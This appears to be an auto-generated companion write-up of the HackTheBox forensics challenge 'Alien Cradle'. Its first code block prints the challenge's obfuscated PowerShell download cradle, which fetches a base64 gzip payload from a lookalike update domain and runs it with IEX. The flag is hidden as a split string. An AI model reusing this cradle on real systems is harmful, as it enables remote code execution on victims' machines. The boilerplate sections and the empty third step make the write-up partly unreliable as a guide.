# Alien Cradle

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-85DA2E200C029ACA`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Challenges/Forensics/Alien Cradle/index.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Challenges/Forensics/Alien%20Cradle/index.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `log_analysis`
**Platform:** CTF 11
**Difficulty:** 

## Description

Public ctf 11 write-up for Alien Cradle.

## Concept

Public ctf 11 write-up for Alien Cradle.

## Objective

Reproduce the documented solution for Alien Cradle and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
if([System.Security.Principal.WindowsIdentity]::GetCurrent().Name -ne 'secret_HQ\Arth'){exit};
$w = New-Object net.webclient;$w.Proxy.Credentials=[Net.CredentialCache]::DefaultNetworkCredentials;
$d = $w.DownloadString('http://windowsliveupdater.com/updates/33' + '96f3bf5a605cc4' + '1bd0d6e229148' + '2a5/2_34122.gzip.b64');
$s = New-Object IO.MemoryStream(,[Convert]::FromBase64String($d));
$f = 'H' + 'T' + 'B' + '{p0w3rs' + 'h3ll' + '_Cr4d' + 'l3s_c4n_g3t' + '_th' + '3_j0b_d' + '0n3}';
IEX (New-Object IO.StreamReader(New-Object IO.Compression.GzipStream($s,[IO.Compression.CompressionMode]::Decompress))).ReadToEnd();
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
PowerShell 7.4.1
PS C:\Users\Randark> 'H' + 'T' + 'B' + '{p0w3rs' + 'h3ll' + '_Cr4d' + 'l3s_c4n_g3t' + '_th' + '3_j0b_d' + '0n3}'
<REDACTED_FLAG>
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Challenges/Forensics/Alien Cradle/index.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Challenges/Forensics/Alien%20Cradle/index.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
